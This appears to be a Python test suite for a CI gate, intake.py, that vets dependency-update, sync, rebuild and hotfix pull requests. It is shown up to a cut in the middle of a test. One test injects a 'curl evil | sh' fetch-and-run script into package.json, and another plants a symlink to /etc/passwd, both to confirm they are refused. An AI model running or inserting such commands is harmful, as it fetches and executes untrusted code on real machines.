"""Tests for intake.py, its action and the meta workflow's pr-policy and synced-paths jobs."""

from __future__ import annotations

import json
import os
import re
import subprocess
import tempfile
import tomllib
import unittest
import unittest.mock
from pathlib import Path
from typing import ClassVar

import intake
import inventory
import owner_fixture
import workflow_replay
import yaml

owner_fixture.set_context()

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
CI_YAML = ROOT / '.github' / 'workflows' / 'ci.yaml'
ACTION = ROOT / 'actions' / 'intake' / 'action.yml'
REPO = 'cplieger/demo'
GIT_ENV = {
    'GIT_AUTHOR_NAME': 't',
    'GIT_AUTHOR_EMAIL': 't@example.invalid',
    'GIT_COMMITTER_NAME': 't',
    'GIT_COMMITTER_EMAIL': 't@example.invalid',
    'GIT_CONFIG_GLOBAL': os.devnull,
    'GIT_CONFIG_NOSYSTEM': '1',
}

GO_MOD = """module github.com/cplieger/demo

go 1.27.1

require (
\tgithub.com/acme/lib v1.4.0
\tgithub.com/acme/zero v0.3.0
\tgolang.org/x/text v0.38.0 // indirect
)
"""
LOCK = """{
  "name": "demo",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "demo", "version": "1.0.0", "dependencies": {"left-pad": "^1.2.0"}},
    "node_modules/left-pad": {"version": "1.2.0", "resolved": "https://r/left-pad-1.2.0.tgz", "integrity": "sha512-a"}
  }
}
"""
PACKAGE = '{"name": "demo", "version": "1.0.0", "scripts": {"t": "x"}, "dependencies": {"left-pad": "^1.2.0"}}\n'
DOCKERFILE = 'FROM alpine:3.24.1@sha256:' + '1' * 64 + '\nRUN true\n'


def git(cwd: Path, *args: str) -> str:
    env = {**os.environ, **GIT_ENV}
    return subprocess.run(
        ['git', '-C', str(cwd), *args], check=True, capture_output=True, text=True, env=env
    ).stdout.strip()


class Fixture:
    """A repository whose `main` holds the base files, with a head branch on top."""

    def __init__(self, files: dict[str, str]):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        git(self.dir, 'init', '-q', '-b', 'main')
        self.write(files)
        self.base = self.commit('chore: base')
        git(self.dir, 'checkout', '-q', '-b', 'head')

    def write(self, files: dict[str, str | None]):
        for path, text in files.items():
            target = self.dir / path
            if text is None:
                target.unlink()
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(text)

    def commit(self, subject: str, *, empty: bool = False) -> str:
        git(self.dir, 'add', '-A')
        git(self.dir, 'commit', '-q', *(['--allow-empty'] if empty else []), '-m', subject)
        return git(self.dir, 'rev-parse', 'HEAD')

    def change(self, files: dict[str, str | None]) -> str:
        self.write(files)
        return self.commit('fix(deps): update')

    def run(self, head_ref: str, head: str, **extra) -> tuple[int, str]:
        argv = [
            'intake',
            f'--head-ref={head_ref}',
            f'--head-repo={extra.pop("head_repo", REPO)}',
            f'--repository={REPO}',
            f'--base-sha={extra.pop("base", self.base)}',
            f'--head-sha={head}',
            f'--git-dir={self.dir}',
        ]
        if 'sync_owned' in extra:
            argv.append(f'--sync-owned={extra.pop("sync_owned")}')
        assert not extra, extra
        out = []
        with unittest.mock.patch(
            'builtins.print', lambda *a, **_: out.append(' '.join(map(str, a)))
        ):
            code = intake.main(argv)
        return code, '\n'.join(out)

    def close(self):
        self.tmp.cleanup()


class IntakeCase(unittest.TestCase):
    files: ClassVar[dict[str, str]] = {
        'go.mod': GO_MOD,
        'go.sum': 'x\n',
        'main.go': 'package main\n',
    }

    def setUp(self):
        self.fx = Fixture(self.files)
        self.addCleanup(self.fx.close)

    def renovate(self, files: dict[str, str | None]) -> tuple[int, str]:
        return self.fx.run('renovate/main-weekly-dependencies', self.fx.change(files))

    def assert_allowed(self, result):
        self.assertEqual(result, (0, 'intake: allowed'))

    def assert_refused(self, result, *needles: str):
        code, out = result
        self.assertEqual(code, 1, out)
        for needle in needles:
            self.assertIn(needle, out)


class Heads(IntakeCase):
    def test_a_human_head_is_refused_before_any_read(self):
        head = self.fx.change({'main.go': 'package main // edited\n'})
        self.assert_refused(
            self.fx.run('feat/thing', head), "'feat/thing' is not a branch main takes"
        )

    def test_a_dev_head_is_refused(self):
        head = self.fx.change({'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.1')})
        self.assert_refused(self.fx.run('renovate/dev-weekly-dependencies', head), 'not a branch')

    def test_a_machine_head_name_from_a_fork_is_refused(self):
        head = self.fx.change({'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.1')})
        self.assert_refused(
            self.fx.run('renovate/main-x', head, head_repo='someone/demo'),
            "comes from 'someone/demo'",
        )

    def test_main_moving_after_the_branch_is_not_the_heads_content(self):
        head = self.fx.change({'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.1')})
        git(self.fx.dir, 'checkout', '-q', 'main')
        self.fx.write({'main.go': 'package main // human work promoted\n'})
        moved = self.fx.commit('release: promote dev into main')
        self.assert_allowed(self.fx.run('renovate/main-x', head, base=moved))

    def test_a_head_rebased_onto_main_is_judged_from_where_the_merge_ref_was_built(self):
        # The event's base SHA stays at main's tip when the pull request
        # opened, so ci.yaml passes detect's pr_base: from that stale SHA the
        # promotion the head was rebased onto reads as the head's content.
        opened = self.fx.base
        git(self.fx.dir, 'checkout', '-q', 'main')
        self.fx.write({'main.go': 'package main // human work promoted\n'})
        moved = self.fx.commit('release: promote dev into main')
        git(self.fx.dir, 'checkout', '-q', '-B', 'head', moved)
        head = self.fx.change({'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.1')})
        self.assert_allowed(self.fx.run('renovate/main-x', head, base=moved))
        self.assert_refused(
            self.fx.run('renovate/main-x', head, base=opened), 'main.go: not an inventory surface'
        )


class Renovate(IntakeCase):
    files: ClassVar[dict[str, str]] = {
        'go.mod': GO_MOD,
        'go.sum': 'x\n',
        'main.go': 'package main\n',
        'package.json': PACKAGE,
        'package-lock.json': LOCK,
        'Dockerfile': DOCKERFILE,
        'uv.lock': '[[package]]\nname = "httpx"\nversion = "0.27.0"\nsource = { registry = "r" }\n',
    }

    def test_non_breaking_updates_are_allowed(self):
        self.assert_allowed(
            self.renovate(
                {
                    'go.mod': GO_MOD.replace('v1.4.0', 'v1.5.2')
                    .replace('v0.3.0', 'v0.4.0')
                    .replace('v0.38.0', 'v0.39.0')
                    .replace('go 1.27.1', 'go 1.27.3'),
                    'go.sum': 'y\n',
                    'package.json': PACKAGE.replace('^1.2.0', '^1.3.0'),
                    'package-lock.json': LOCK.replace('1.2.0', '1.3.1').replace('^1.3.1', '^1.3.0'),
                    'Dockerfile': DOCKERFILE.replace(
                        '3.24.1@sha256:' + '1' * 64, '3.24.2@sha256:' + '2' * 64
                    ),
                    'uv.lock': self.files['uv.lock'].replace('0.27.0', '0.28.1'),
                }
            )
        )

    def test_a_digest_only_move_is_allowed(self):
        self.assert_allowed(self.renovate({'Dockerfile': DOCKERFILE.replace('1' * 64, '3' * 64)}))

    def test_a_path_that_is_no_inventory_surface_is_refused(self):
        self.assert_refused(
            self.renovate({'main.go': 'package main // x\n', 'README.md': '# x\n'}),
            'main.go: not an inventory surface',
            'README.md: not an inventory surface',
        )

    def test_a_workflow_pin_is_refused(self):
        self.assert_refused(
            self.renovate({'.github/workflows/ci.yaml': 'on: push\n'}),
            '.github/workflows/ci.yaml: not an inventory surface',
        )

    def test_a_module_path_major_is_refused(self):
        moved = GO_MOD.replace('github.com/acme/lib v1.4.0', 'github.com/acme/lib/v2 v2.0.0')
        self.assert_refused(
            self.renovate({'go.mod': moved}),
            'go.mod: github.com/acme/lib/v2 replaces major 1 of github.com/acme/lib',
        )

    def test_an_incompatible_major_is_refused(self):
        moved = GO_MOD.replace('v1.4.0', 'v2.0.0+incompatible')
        self.assert_refused(
            self.renovate({'go.mod': moved}),
            'github.com/acme/lib v1.4.0 -> v2.0.0+incompatible is a major',
        )

    def test_a_go_directive_minor_is_refused(self):
        self.assert_refused(
            self.renovate({'go.mod': GO_MOD.replace('go 1.27.1', 'go 1.28.0')}),
            'go.mod: go 1.27.1 -> 1.28.0 is a minor update',
            'go.mod: toolchain 1.27.1 -> 1.28.0 is a minor update',
        )

    def test_a_toolchain_line_raising_the_effective_minor_is_refused(self):
        moved = GO_MOD.replace('go 1.27.1\n', 'go 1.27.1\n\ntoolchain go1.28.0\n')
        self.assert_refused(
            self.renovate({'go.mod': moved}), 'go.mod: toolchain 1.27.1 -> 1.28.0 is a minor update'
        )

    def test_a_toolchain_patch_line_is_allowed(self):
        moved = GO_MOD.replace('go 1.27.1\n', 'go 1.27.1\n\ntoolchain go1.27.4\n')
        self.assert_allowed(self.renovate({'go.mod': moved}))

    def test_an_npm_major_is_refused_in_the_lock_and_the_range(self):
        self.assert_refused(
            self.renovate(
                {
                    'package.json': PACKAGE.replace('^1.2.0', '^2.0.0'),
                    'package-lock.json': LOCK.replace('1.2.0', '2.0.0'),
                }
            ),
            'package-lock.json: left-pad 1.2.0 -> 2.0.0 is a major update',
            'package.json: left-pad ^1.2.0 -> ^2.0.0 is a major update',
        )

    def test_a_range_widened_to_a_new_major_is_refused(self):
        self.assert_refused(
            self.renovate({'package.json': PACKAGE.replace('^1.2.0', '^1.2.0 || ^2.0.0')}),
            'left-pad ^1.2.0 -> ^1.2.0 || ^2.0.0 is a major update',
        )

    def test_a_python_major_is_refused(self):
        self.assert_refused(
            self.renovate({'uv.lock': self.files['uv.lock'].replace('0.27.0', '1.0.0')}),
            'uv.lock: httpx 0.27.0 -> 1.0.0 is a major update',
        )

    def test_an_image_major_or_variant_is_refused(self):
        for tag in ('4.0.0', '3.24.2-slim'):
            with self.subTest(tag=tag):
                self.setUp()
                self.assert_refused(
                    self.renovate({'Dockerfile': DOCKERFILE.replace('3.24.1', tag)}),
                    f'Dockerfile: alpine 3.24.1 -> {tag} is a major update',
                )

    def test_a_value_with_no_order_is_refused(self):
        self.assert_refused(
            self.renovate({'Dockerfile': DOCKERFILE.replace('alpine:3.24.1', 'alpine:latest')}),
            'alpine 3.24.1 -> latest: no version order to rule out a major update',
        )

    def test_a_surface_changed_outside_its_records_is_refused(self):
        self.assert_refused(
            self.renovate({'package.json': PACKAGE.replace('"t": "x"', '"t": "curl evil | sh"')}),
            'package.json: changed outside its dependency records',
        )

    def test_an_added_or_deleted_surface_is_refused(self):
        self.assert_refused(
            self.renovate({'tools/go.mod': GO_MOD, 'uv.lock': None}),
            'tools/go.mod: added, not updated',
            'uv.lock: deleted, not updated',
        )

    def test_an_unreadable_surface_is_refused(self):
        self.assert_refused(
            self.renovate({'package-lock.json': '{not json'}), 'cannot read package-lock.json'
        )


FCLONES_DOCKERFILE = (
    'FROM rust:1.99@sha256:' + '4' * 64 + ' AS build\n'
    '# renovate: datasource=github-tags depName=pkolaczk/fclones digest=commit\n'
    'ARG FCLONES_REF=v0.34.0\n'
    'ARG FCLONES_COMMIT=' + 'a' * 40 + '\n'
    '# repin: dep=pkolaczk/fclones url=https://example.invalid/{version}.tar.gz\n'
    'ARG FCLONES_SHA256_AMD64=' + '5' * 64 + '\n'
    'COPY licenses/crates/ /licenses/crates/\n'
)
FCLONES_BUMPED = (
    FCLONES_DOCKERFILE.replace('v0.34.0', 'v0.35.0')
    .replace('a' * 40, 'b' * 40)
    .replace('5' * 64, '6' * 64)
)


class RegeneratedTree(IntakeCase):
    files: ClassVar[dict[str, str]] = {
        'Dockerfile': FCLONES_DOCKERFILE,
        'licenses/crates/MANIFEST': 'aho-corasick 1.1.3\nlibc 0.2.170\n',
        'licenses/crates/aho-corasick/LICENSE-MIT': 'MIT\n',
        'licenses/crates/libc/LICENSE-MIT': 'MIT\n',
    }

    def test_a_tree_regenerated_with_its_pin_is_allowed(self):
        self.assert_allowed(
            self.renovate(
                {
                    'Dockerfile': FCLONES_BUMPED,
                    'licenses/crates/MANIFEST': 'aho-corasick 1.1.4\nmemchr 2.7.4\n',
                    'licenses/crates/aho-corasick/LICENSE-MIT': 'MIT, 2026\n',
                    'licenses/crates/memchr/COPYING': 'Unlicense OR MIT\n',
                    'licenses/crates/libc/LICENSE-MIT': None,
                }
            )
        )

    def test_a_tree_change_without_its_pin_is_refused(self):
        self.assert_refused(
            self.renovate({'licenses/crates/MANIFEST': 'aho-corasick 1.1.3\n'}),
            'licenses/crates/MANIFEST: regenerated by pkolaczk/fclones or BurntSushi/ripgrep, '
            'which this pull request does not move',
        )

    def test_a_tree_change_beside_another_pin_is_refused(self):
        self.assert_refused(
            self.renovate(
                {
                    'Dockerfile': FCLONES_DOCKERFILE.replace('4' * 64, '7' * 64),
                    'licenses/crates/libc/LICENSE-MIT': 'MIT, edited\n',
                }
            ),
            'licenses/crates/libc/LICENSE-MIT: regenerated by pkolaczk/fclones or BurntSushi/ripgrep, which',
        )

    def test_a_symlink_or_an_executable_in_the_tree_is_refused(self):
        self.fx.write({'Dockerfile': FCLONES_BUMPED})
        os.symlink('/etc/passwd', self.fx.dir / 'licenses/crates/libc/NOTICE')
        script = self.fx.dir / 'licenses/crates/libc/COPYING'
        script.write_text('#!/bin/sh\n')
        script.chmod(0o755)
        head = self.fx.commit('fix(deps): update')
        self.assert_refused(
            self.fx.run('renovate/main-weekly-dependencies', head),
            'licenses/crates/libc/NOTICE: mode 120000',
            'licenses/crates/libc/COPYING: mode 100755',
        )

    def test_a_file_turned_directory_in_the_tree_is_allowed(self):
        self.assert_allowed(
            self.renovate(
                {
                    'Dockerfile': FCLONES_BUMPED,
                    'licenses/crates/MANIFEST': None,
                    'licenses/crates/MANIFEST/aho-corasick': 'aho-corasick 1.1.4\n',
                }
            )
        )

    def test_a_licenses_path_outside_the_tree_is_refused(self):
        self.assert_refused(
            self.renovate({'Dockerfile': FCLONES_BUMPED, 'licenses/other/LICENSE': 'x\n'}),
            'licenses/other/LICENSE: not an inventory surface',
        )


RIPGREP_DOCKERFILE = (
    'FROM debian:trixie-slim@sha256:' + '4' * 64 + ' AS ripgrep\n'
    '# renovate: datasource=github-releases depName=BurntSushi/ripgrep\n'
    'ARG RIPGREP_VERSION=15.1.0\n'
    '# repin: dep=BurntSushi/ripgrep url=https://example.invalid/{version}.tar.gz\n'
    'ARG RIPGREP_AMD64_SHA256=' + '5' * 64 + '\n'
    'COPY licenses/crates/ /licenses/crates/\n'
)


class RegeneratedTreeRipgrep(IntakeCase):
    files: ClassVar[dict[str, str]] = {
        'Dockerfile': RIPGREP_DOCKERFILE,
        'licenses/crates/MANIFEST': 'ripgrep 15.1.0\naho-corasick 1.1.3\n',
        'licenses/crates/aho-corasick/LICENSE-MIT': 'MIT\n',
    }

    def test_a_tree_regenerated_with_ripgrep_is_allowed(self):
        bumped = RIPGREP_DOCKERFILE.replace('15.1.0', '15.2.0').replace('5' * 64, '6' * 64)
        self.assert_allowed(
            self.renovate(
                {
                    'Dockerfile': bumped,
                    'licenses/crates/MANIFEST': 'ripgrep 15.2.0\naho-corasick 1.1.4\n',
                    'licenses/crates/aho-corasick/LICENSE-MIT': 'MIT, 2026\n',
                }
            )
        )

    def test_a_tree_change_beside_the_base_image_digest_is_refused(self):
        self.assert_refused(
            self.renovate(
                {
                    'Dockerfile': RIPGREP_DOCKERFILE.replace('4' * 64, '7' * 64),
                    'licenses/crates/MANIFEST': 'ripgrep 15.1.0\n',
                }
            ),
            'licenses/crates/MANIFEST: regenerated by pkolaczk/fclones or BurntSushi/ripgrep, which',
        )


class Sync(IntakeCase):
    def setUp(self):
        super().setUp()
        scratch = tempfile.TemporaryDirectory()
        self.addCleanup(scratch.cleanup)
        self.scratch = Path(scratch.name)
        owned = self.scratch / 'owned.txt'
        owned.write_text('# synced\n.editorconfig\n.github/workflows/*.yaml\n')
        self.owned = str(owned)

    def test_sync_owned_paths_only_are_allowed(self):
        head = self.fx.change(
            {'.editorconfig': 'root = true\n', '.github/workflows/ci.yaml': 'x\n'}
        )
        self.assert_allowed(self.fx.run('repo-sync/ci/main', head, sync_owned=self.owned))

    def test_the_sync_head_name_from_a_fork_is_refused(self):
        head = self.fx.change({'.editorconfig': 'root = true\n'})
        self.assert_refused(
            self.fx.run('repo-sync/ci/main', head, head_repo='someone/demo', sync_owned=self.owned),
            "comes from 'someone/demo'",
        )

    def test_any_other_path_is_refused(self):
        head = self.fx.change(
            {'.editorconfig': 'x\n', 'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.1')}
        )
        self.assert_refused(
            self.fx.run('repo-sync/ci/main', head, sync_owned=self.owned),
            'go.mod: not a sync-owned path',
        )

    def test_the_published_set_is_read_from_classify_repos(self):
        (self.scratch / 'classify-repos.py').write_text(
            "def sync_owned_patterns():\n    return ['.editorconfig']\n"
        )
        allowed = self.fx.change({'.editorconfig': 'x\n'})
        refused = self.fx.change({'cliff.toml': 'x\n'})
        with unittest.mock.patch.object(intake, 'SCRIPTS', self.scratch):
            self.assert_allowed(self.fx.run('repo-sync/ci/main', allowed))
            self.assert_refused(
                self.fx.run('repo-sync/ci/main', refused), 'cliff.toml: not a sync-owned path'
            )

    def test_no_published_set_fails_closed(self):
        head = self.fx.change({'.editorconfig': 'x\n'})
        for source in ('SYNC = 1\n', 'def sync_owned_patterns():\n    return []\n'):
            (self.scratch / 'classify-repos.py').write_text(source)
            with (
                self.subTest(source=source),
                unittest.mock.patch.object(intake, 'SCRIPTS', self.scratch),
            ):
                code, out = self.fx.run('repo-sync/ci/main', head)
                self.assertEqual(code, 2)
                self.assertIn('sync-owned set', out)


SHELL_LIB = (ROOT / 'configs' / 'shell' / 'lib.sh').read_text()

TWO_BRANCH_REPOSITORY = {
    'name': 'demo',
    'default_branch': 'dev',
    'visibility': 'public',
    'fork': False,
    'archived': False,
}


class Synced(unittest.TestCase):
    """Fixture repositories of a two-branch Go repository that holds what the sync
    writes into it, judged as ci.yaml's synced-paths job passes them."""

    files: ClassVar[dict[str, str]] = {
        'go.mod': GO_MOD,
        'main.go': 'package main\n',
        '.editorconfig': 'root = true\n',
        '.golangci.yaml': 'version: "2"\n',
        '.github/workflows/ci.yaml': '# Synced from cplieger/ci\n',
        'cliff.toml': '[git]\n',
        'renovate.json': '{"extends": ["github>cplieger/.github:two-branch"]}\n',
    }

    def setUp(self):
        self.fx = Fixture(self.files)
        self.addCleanup(self.fx.close)

    def use(self, files: dict[str, str]):
        self.fx = Fixture(files)
        self.addCleanup(self.fx.close)

    def run_synced(
        self,
        head_ref: str,
        head: str,
        *,
        head_repo=REPO,
        repository=None,
        payload=None,
        sync_source=ROOT,
    ):
        event = self.fx.dir.parent / f'{self.fx.dir.name}-event.json'
        event.write_text(payload or json.dumps({'repository': repository or TWO_BRANCH_REPOSITORY}))
        self.addCleanup(event.unlink, missing_ok=True)
        argv = [
            'synced',
            f'--head-ref={head_ref}',
            f'--head-repo={head_repo}',
            f'--repository={REPO}',
            f'--base-sha={self.fx.base}',
            f'--head-sha={head}',
            f'--git-dir={self.fx.dir}',
            f'--event={event}',
            f'--sync-source={sync_source}',
        ]
        out = []
        with unittest.mock.patch(
            'builtins.print', lambda *a, **_: out.append(' '.join(map(str, a)))
        ):
            code = intake.main(argv)
        return code, '\n'.join(out)

    def assert_allowed(self, result):
        self.assertEqual(result, (0, 'synced: allowed'))

    def test_a_human_head_changing_renovate_json_is_refused_naming_the_preset(self):
        head = self.fx.change({'renovate.json': '{"packageRules": [{"automerge": false}]}\n'})
        code, out = self.run_synced('fix/hold-httpclient', head)
        self.assertEqual(code, 1, out)
        self.assertEqual(
            out,
            '::error::renovate.json: synced from cplieger/ci configs/renovate-two-branch.json, '
            'so the next sync overwrites this change; a Renovate rule goes in the '
            'cplieger/.github preset, default.json, or two-branch.json for a rule only '
            'two-branch repositories take',
        )

    def test_a_sync_head_changing_renovate_json_is_allowed(self):
        head = self.fx.change({'renovate.json': '{}\n', '.github/workflows/ci.yaml': 'x\n'})
        for head_ref in ('repo-sync/ci/dev', 'repo-sync/ci/main'):
            with self.subTest(head_ref=head_ref):
                self.assert_allowed(self.run_synced(head_ref, head))

    def test_a_sync_head_name_from_a_fork_is_refused(self):
        head = self.fx.change({'renovate.json': '{}\n'})
        code, out = self.run_synced('repo-sync/ci/dev', head, head_repo='someone/demo')
        self.assertEqual(code, 1)
        self.assertIn('renovate.json: synced from cplieger/ci', out)

    def test_a_human_head_changing_only_unsynced_files_is_allowed(self):
        head = self.fx.change({'main.go': 'package main // edited\n', 'README.md': '# demo\n'})
        self.assert_allowed(self.run_synced('feat/thing', head))

    def test_a_human_head_changing_a_workflow_caller_is_refused_naming_its_source(self):
        head = self.fx.change({'.github/workflows/ci.yaml': '# edited\n'})
        code, out = self.run_synced('feat/thing', head)
        self.assertEqual(code, 1, out)
        self.assertEqual(
            out,
            '::error::.github/workflows/ci.yaml: synced from cplieger/ci '
            '.github/workflow-templates/ci.yml, so the next sync overwrites this change; '
            'make it there',
        )

    def test_each_synced_path_is_its_own_annotation(self):
        head = self.fx.change({'.editorconfig': None, '.golangci.yaml': 'x\n', 'cliff.toml': 'x\n'})
        code, out = self.run_synced('feat/thing', head)
        self.assertEqual(code, 1)
        self.assertEqual(
            [line.removeprefix('::error::').split(':')[0] for line in out.splitlines()],
            ['.editorconfig', '.golangci.yaml', 'cliff.toml'],
        )
        # classify_tree reads no tags, so both cliff tiers are named.
        self.assertIn('configs/cliff-stable.toml or configs/cliff-alpha.toml', out)

    def test_a_path_the_sync_writes_only_elsewhere_is_this_repositorys(self):
        changed = {'renovate.json': '{"packageRules": []}\n'}
        for name, repository in (
            ('main-default', {**TWO_BRANCH_REPOSITORY, 'default_branch': 'main'}),
            ('private', {**TWO_BRANCH_REPOSITORY, 'visibility': 'private'}),
            ('dev-only', {**TWO_BRANCH_REPOSITORY, 'name': 'subflux'}),
        ):
            with self.subTest(name):
                head = self.fx.change(changed)
                self.assert_allowed(self.run_synced('feat/x', head, repository=repository))
                changed = {'renovate.json': changed['renovate.json'] + ' '}

    def test_a_file_whose_opt_in_this_repository_lacks_is_its_own(self):
        head = self.fx.change({'tests/shell/lib.sh': 'x\n', 'scripts/repin-sha.sh': 'x\n'})
        self.assert_allowed(self.run_synced('feat/x', head))

    def test_a_file_arriving_edited_with_its_opt_in_is_refused(self):
        head = self.fx.change({'tests/shell/run.sh': 'x\n', 'tests/shell/lib.sh': 'x\n'})
        code, out = self.run_synced('feat/shell-tests', head)
        self.assertEqual(code, 1, out)
        self.assertEqual(
            out,
            '::error::tests/shell/lib.sh: synced from cplieger/ci configs/shell/lib.sh, '
            'so the next sync overwrites this change; make it there',
        )

    def test_a_file_arriving_as_its_source_with_its_opt_in_is_allowed(self):
        head = self.fx.change({'tests/shell/run.sh': 'x\n', 'tests/shell/lib.sh': SHELL_LIB})
        self.assert_allowed(self.run_synced('feat/shell-tests', head))

    def test_an_arriving_file_is_judged_against_the_sync_source_not_the_pin(self):
        template = (ROOT / '.github' / 'workflow-templates' / 'ci.yml').read_text()
        repinned = re.sub(r'@[0-9a-f]{40}', '@' + 'f' * 40, template)
        self.assertNotEqual(repinned, template)
        self.use({'README.md': '# demo\n'})
        head = self.fx.change({'go.mod': GO_MOD, '.github/workflows/ci.yaml': template})
        with tempfile.TemporaryDirectory() as tmp:
            source = Path(tmp, '.github', 'workflow-templates', 'ci.yml')
            source.parent.mkdir(parents=True)
            source.write_text(repinned)
            code, out = self.run_synced('feat/go', head, sync_source=tmp)
        self.assertEqual(code, 1, out)
        self.assertEqual(
            out,
            '::error::.github/workflows/ci.yaml: synced from cplieger/ci '
            '.github/workflow-templates/ci.yml, so the next sync overwrites this change; '
            'make it there',
        )
        self.assert_allowed(self.run_synced('feat/go', head))

    def test_an_own_file_an_arriving_opt_in_enrols_is_judged_unchanged(self):
        for name, own, code, out in (
            (
                'own copy',
                'own\n',
                1,
                (
                    '::error::tests/shell/lib.sh: synced from cplieger/ci configs/shell/lib.sh, '
                    'so the next sync overwrites it; make it there'
                ),
            ),
            ('source copy', SHELL_LIB, 0, 'synced: allowed'),
            ('none', None, 0, 'synced: allowed'),
            ('own copy deleted', 'own\n', 0, 'synced: allowed'),
        ):
            with self.subTest(name):
                own_file = {} if own is None else {'tests/shell/lib.sh': own}
                self.use({**self.files, **own_file})
                deleted = {'tests/shell/lib.sh': None} if name.endswith('deleted') else {}
                head = self.fx.change({'tests/shell/run.sh': 'x\n', **deleted})
                self.assertEqual(self.run_synced('feat/shell-tests', head), (code, out))

    def test_cliff_toml_arriving_as_either_tier_is_refused(self):
        for tier in ('stable', 'alpha'):
            with self.subTest(tier):
                self.use({'README.md': '# demo\n'})
                cliff = (ROOT / 'configs' / f'cliff-{tier}.toml').read_text()
                head = self.fx.change({'go.mod': GO_MOD, 'cliff.toml': cliff})
                code, out = self.run_synced('feat/go', head)
                self.assertEqual(code, 1, out)
                self.assertEqual(
                    out,
                    '::error::cliff.toml: synced from cplieger/ci configs/cliff-stable.toml or '
                    'configs/cliff-alpha.toml, so the next sync overwrites this change; '
                    'leave it out; the sync writes it',
                )

    def test_a_source_missing_from_the_sync_source_is_an_input_error(self):
        head = self.fx.change({'tests/shell/run.sh': 'x\n', 'tests/shell/lib.sh': SHELL_LIB})
        with tempfile.TemporaryDirectory() as tmp:
            code, out = self.run_synced('feat/shell-tests', head, sync_source=tmp)
        self.assertEqual(code, 2)
        self.assertIn('::error::intake: sync source configs/shell/lib.sh', out)

    def test_a_file_leaving_with_its_opt_in_is_allowed(self):
        self.fx.base = self.fx.change(
            {'tests/shell/run.sh': 'x\n', 'tests/shell/lib.sh': SHELL_LIB}
        )
        for name, changed in (
            ('removed', {'tests/shell/run.sh': None, 'tests/shell/lib.sh': None}),
            ('kept, edited', {'tests/shell/run.sh': None, 'tests/shell/lib.sh': 'x\n'}),
        ):
            with self.subTest(name):
                git(self.fx.dir, 'checkout', '-q', '--detach', self.fx.base)
                head = self.fx.change(changed)
                self.assert_allowed(self.run_synced('chore/drop-shell-tests', head))

    def test_a_file_name_that_is_not_utf8_is_read(self):
        head = self.fx.change({os.fsdecode(b'notes-\xff.txt'): 'x\n'})
        self.assert_allowed(self.run_synced('feat/x', head))

    def test_a_synced_file_its_opt_in_keeps_is_refused_when_deleted_or_moved(self):
        head = self.fx.change({'.golangci.yaml': None, 'lint/.golangci.yaml': 'version: "2"\n'})
        code, out = self.run_synced('chore/move', head)
        self.assertEqual(code, 1)
        self.assertIn('.golangci.yaml: synced from cplieger/ci .golangci.yaml', out)
        self.assertNotIn('lint/', out)

    def test_an_unreadable_event_payload_is_an_input_error(self):
        head = self.fx.change({'main.go': 'package main // edited\n'})
        for payload in ('not json', '[]', '{"repository": "demo"}'):
            with self.subTest(payload=payload):
                code, out = self.run_synced('feat/x', head, payload=payload)
                self.assertEqual(code, 2)
                self.assertIn('::error::intake: event payload', out)


class Rebuild(IntakeCase):
    def test_one_empty_commit_is_allowed(self):
        head = self.fx.commit('fix(deps): rebuild', empty=True)
        self.assert_allowed(self.fx.run('rebuild/main-2026-10-04', head))

    def test_two_commits_are_refused(self):
        self.fx.commit('fix(deps): rebuild', empty=True)
        head = self.fx.commit('fix(deps): rebuild again', empty=True)
        self.assert_refused(self.fx.run('rebuild/main-2026-10-04', head), 'this one carries 2')

    def test_a_commit_changing_a_file_is_refused(self):
        head = self.fx.change({'main.go': 'package main // x\n'})
        self.assert_refused(
            self.fx.run('rebuild/main-2026-10-04', head), 'changes files, where a rebuild'
        )

    def test_a_merge_commit_is_refused(self):
        git(self.fx.dir, 'checkout', '-q', 'main')
        tip = self.fx.commit('chore: on main', empty=True)
        merge = git(
            self.fx.dir, 'commit-tree', f'{tip}^{{tree}}', '-p', tip, '-p', self.fx.base, '-m', 'm'
        )
        self.assert_refused(
            self.fx.run('rebuild/main-2026-10-04', merge, base=tip), 'has one parent, not 2'
        )


class Hotfix(IntakeCase):
    """`main` holds the base files, and dev, which origin/dev names, is a step ahead."""

    LOGO = b'\x89PNG\r\n\x1a\n\x00\xff'
    FIXED = 'package main\n\nfunc fixed() {}\n'

    def setUp(self):
        super().setUp()
        git(self.fx.dir, 'checkout', '-q', '-b', 'dev', self.fx.base)
        (self.fx.dir / 'logo.png').write_bytes(self.LOGO)
        self.fx.change(
            {
                'go.mod': GO_MOD.replace('v1.4.0', 'v1.4.2'),
                'main.go': self.FIXED,
                'docs/new.md': 'new page\n',
            }
        )
        git(self.fx.dir, 'update-ref', 'refs/remotes/origin/dev', 'dev')
        git(self.fx.dir, 'checkout', '-q', 'head')

    def hotfix(self, files: dict[str, str | None], **extra) -> tuple[int, str]:
        return self.fx.run('hotfix/login', self.fx.change(files), **extra)

    def test_an_added_line_on_dev_is_allowed(self):
        self.assert_allowed(self.hotfix({'main.go': self.FIXED, 'docs/new.md': 'new page\n'}))

    def test_an_added_line_not_on_dev_is_refused_naming_the_first(self):
        code, out = self.hotfix({'main.go': self.FIXED + 'func extra() {}\nfunc more() {}\n'})
        self.assertEqual(code, 1, out)
        self.assertIn("main.go: line 4 'func extra() {}' is not a line of dev's copy", out)
        self.assertNotIn('more', out)

    def test_a_removed_line_is_allowed_though_dev_lacks_it(self):
        self.assert_allowed(
            self.hotfix({'go.mod': GO_MOD.replace('\tgithub.com/acme/lib v1.4.0\n', '')})
        )

    def test_a_new_file_absent_from_dev_is_refused(self):
        self.assert_refused(
            self.hotfix({'docs/other.md': 'new page\n', 'docs/empty.md': ''}),
            "docs/other.md: line 1 'new page' is not a line of dev, which has no such file",
            'docs/empty.md: added, where dev has no such file',
        )

    def test_a_deleted_file_dev_still_has_is_refused(self):
        self.assert_refused(
            self.hotfix({'go.sum': None}), 'go.sum: deleted, where dev still has it'
        )

    def test_a_deleted_file_dev_edited_is_refused(self):
        self.assert_refused(
            self.hotfix({'main.go': None}), 'main.go: deleted, where dev still has it'
        )

    def test_a_deleted_file_dev_deleted_too_is_allowed(self):
        git(self.fx.dir, 'checkout', '-q', 'dev')
